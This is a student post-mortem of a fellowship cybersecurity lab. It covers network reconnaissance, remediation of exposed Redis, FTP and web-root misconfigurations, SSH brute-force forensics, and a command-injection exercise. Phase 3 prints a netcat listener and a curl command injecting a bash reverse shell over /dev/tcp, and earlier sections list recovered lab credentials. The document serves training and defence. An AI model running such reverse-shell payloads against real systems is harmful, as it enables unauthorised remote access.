# Phase 1 Final Reckoning — TEPP Post-Mortem
**Operator:** Osasu
**Date:** May 31, 2026
**Repository:** https://github.com/osasu-io/s20-operation-final-reckoning
**TKH Innovation Fellowship 2026 | Phase 1 | Cybersecurity**

---

## Phase 0: Reconnaissance

### Triage Network — 172.100.0.0/24
A network scan using `nmap -sV -sC -p- 172.100.0.0/24` revealed four live hosts within the triage subnet. The gateway at 172.100.0.1 exposed SSH on port 22 running OpenSSH 9.6p1. Host 172.100.0.11 exposed Redis 8.8.0 on port 6379 with no authentication configured and bound to all interfaces (`0.0.0.0`). Host 172.100.0.12 exposed an FTP service (vsftpd 3.0.2) on port 21 with virtual user authentication. Host 172.100.0.13 returned no open TCP or UDP ports but responded to ICMP, indicating a live host with a non-network-facing vulnerability; manual inspection via `docker exec` revealed a world-writable web root directory at `/var/www/html` with permissions set to `777`.

### Breach Network — 172.80.0.0/24
A network scan of `172.80.0.0/24` identified two live hosts. The gateway at 172.80.0.1 ran OpenSSH 9.6p1, while the primary target at 172.80.0.10 ran OpenSSH 10.2 on port 22. The server accepted password-based authentication, which informed the Phase 2 approach of credential brute-forcing. The SSH service's penalty system actively blocked rapid connection attempts, requiring slowed single-threaded attacks to avoid triggering rate-limiting defenses.

### Exploitation Network — 172.60.0.0/24
A network scan of `172.60.0.0/24` revealed two live hosts. The gateway at 172.60.0.1 ran OpenSSH 9.6p1, while the target at 172.60.0.10 ran a Python BaseHTTPServer on port 80. Source code inspection via `docker exec` revealed a vulnerable Python web application that accepted user-supplied input through the `/exec?cmd=` endpoint and passed it directly to `subprocess.Popen()` with `shell=True`, enabling unauthenticated remote command injection.

---

## Phase 1: Rapid Triage

### Server 1 — 172.100.0.11
**Vulnerability Identified:**
Redis 8.8.0 was exposed on port 6379 with no authentication (`requirepass` was empty) and bound to all interfaces (`bind=0.0.0.0`). This was confirmed by connecting directly via `redis-cli -h 172.100.0.11` without credentials and running `CONFIG GET requirepass`, which returned an empty string.

**Remediation Commands:**
redis-cli -h 172.100.0.11
CONFIG SET requirepass "StrongPass123!"
CONFIG SET bind "127.0.0.1"

**Before State:**
- `requirepass`: empty (no authentication required)
- `bind`: `0.0.0.0` (listening on all interfaces)

**After State:**
- `requirepass`: `StrongPass123!` (authentication required)
- `bind`: `127.0.0.1` (loopback only)

**Analysis:**
An unauthenticated, externally accessible Redis instance represents a critical risk in enterprise environments. Attackers can read and write arbitrary data, overwrite configuration files, and in some versions achieve remote code execution by writing SSH keys or cron jobs to the filesystem (Offensive Security, 2024). Binding Redis to all interfaces with no password violates the principle of least privilege and exposes sensitive cached application data to anyone with network access.

---

### Server 2 — 172.100.0.12
**Vulnerability Identified:**
vsftpd 3.0.2 was running on port 21 with virtual user credentials stored in a world-readable plaintext file (`/etc/vsftpd/virtual_users.txt`, permissions `644`). Credentials were recovered by entering the container and reading the file directly: username `admin`, password `4jx6aYFICFXKXVhC`. Write access was also enabled via `write_enable=YES` in the configuration.

**Remediation Commands:**
docker exec -it broken_server_2 /bin/sh
chmod 600 /etc/vsftpd/virtual_users.txt
sed -i 's/write_enable=YES/write_enable=NO/' /etc/vsftpd/vsftpd.conf

**Before State:**
- `/etc/vsftpd/virtual_users.txt`: permissions `644` (world-readable), plaintext credentials
- `write_enable=YES` in vsftpd.conf

**After State:**
- `/etc/vsftpd/virtual_users.txt`: permissions `600` (root-only)
- `write_enable=NO` in vsftpd.conf

**Analysis:**
Storing credentials in a world-readable plaintext file eliminates any meaningful access control, as any process or user on the system can trivially recover them (OWASP, 2021). In an enterprise environment, this misconfiguration would allow lateral movement by any attacker who gains initial foothold on the host. Disabling write access further limits the blast radius by preventing attackers from uploading malicious files through the FTP service.

---

### Server 3 — 172.100.0.13
**Vulnerability Identified:**
The host presented no open network ports but was confirmed live via ICMP. Manual inspection via `docker exec` revealed `/var/www/html` had permissions set to `drwxrwxrwx` (777), meaning any user or process could write files to the web root.

**Remediation Commands:**
docker exec -it broken_server_3 /bin/sh
chmod 755 /var/www/html

**Before State:**
- `/var/www/html`: `drwxrwxrwx` (777) — world-writable

**After State:**
- `/var/www/html`: `drwxr-xr-x` (755) — owner write only

**Analysis:**
A world-writable web root allows any authenticated or unauthenticated user with filesystem access to plant arbitrary files, including web shells, malware, or defacement content (NIST, 2023). In a production environment, this misconfiguration could enable an attacker to achieve persistent code execution through the web server process. Restricting write permissions to the owning user enforces the principle of least privilege and prevents unauthorized file placement.

---

## Phase 2: The Breach

**Cracked Credentials:**
- Username: `root`
- Password: `admin123`

**Forensic Evidence:**
- Exact Timestamp of Successful Login: Not recorded — auth.log lacked timestamps (misconfigured logging)
- Attacker IP Address: `172.80.0.1`
- Successful login entry: `Accepted password for root from 172.80.0.1 port 37374 ssh2`

**Engineered iptables Rule:**
sudo iptables -A INPUT -p tcp --dport 22 -s 172.80.0.1 -j DROP

**SOC Analysis:**
A single IP-based iptables block rule is insufficient as a standalone defensive measure because it addresses only the known attacker IP at the time of detection, leaving the system vulnerable to the same attack from any other address (NIST, 2023). In a real SOC environment, this rule would be supplemented with fail2ban or equivalent tooling to automatically block IPs after a configurable number of failed attempts, SSH key-based authentication enforcement to eliminate password-based brute force entirely, and centralized SIEM log ingestion with timestamped auth events to support proper forensic timelines. The absence of timestamps in this system's auth logs represents a separate critical logging misconfiguration that would hinder incident response in a real breach.

---

## Phase 3: Full Spectrum

**Listener Configuration:**
Netcat was used to establish a listener on port 4444 of the host machine (172.60.0.1):
nc -lvnp 4444

**Reverse Shell Payload:**
curl -G "http://172.60.0.10/exec" --data-urlencode "cmd=bash -i >& /dev/tcp/172.60.0.1/4444 0>&1"

**Command Injection Explanation:**
Command injection occurs when user-supplied input is passed directly to a system shell without sanitization or validation, allowing an attacker to execute arbitrary operating system commands (OWASP, 2021). This application is susceptible because the `/exec?cmd=` endpoint extracts the `cmd` parameter from the URL path and passes it to `subprocess.Popen(cmd, shell=True)` without any filtering, escaping, or allowlisting. The `shell=True` argument is the critical enabler — it instructs Python to invoke the system shell to interpret the command string, which means any shell metacharacters or operators in the input are executed as intended by the attacker.

**Forensic Evidence:**
- Process ID (PID): `1`
- User-Agent: `curl/8.5.0`

**Lockdown Command:**
sudo iptables -A INPUT -p tcp --dport 80 -s 172.60.0.0/24 -j DROP

**Final Analytical Paragraph:**
Executing this attack from both sides reveals a fundamental asymmetry in offensive and defensive security: the attacker needs only one exploitable path, while the defender must close every one (Schneier, 2000). Triggering command injection required only knowledge of a single vulnerable endpoint and a single curl command, while effective defense requires input validation, safe subprocess APIs, network segmentation, and runtime monitoring working simultaneously. If a single defensive control could have stopped this breach entirely, it would have been replacing `subprocess.Popen(cmd, shell=True)` with a parameterized subprocess call using an explicit argument list — this would have neutralized the injection vector entirely regardless of what input the attacker supplied. This experience reinforces that secure-by-design coding practices at the application layer are more effective than perimeter controls applied after deployment, because network rules can be bypassed through legitimate traffic channels while input sanitization eliminates the vulnerability at its root.

---

## References

Hydra Project. (2023). THC-Hydra: A fast and flexible online password cracking tool. https://github.com/vanhauser-thc/thc-hydra

National Institute of Standards and Technology. (2023). *Guide to general server security* (NIST SP 800-123). U.S. Department of Commerce. https://doi.org/10.6028/NIST.SP.800-123

Offensive Security. (2024). *Redis exploitation techniques*. https://www.exploit-db.com

OWASP Foundation. (2021). *OWASP Top Ten: A03 injection*. https://owasp.org/Top10/A03_2021-Injection/

Schneier, B. (2000). *Secrets and lies: Digital security in a networked world*. Wiley.
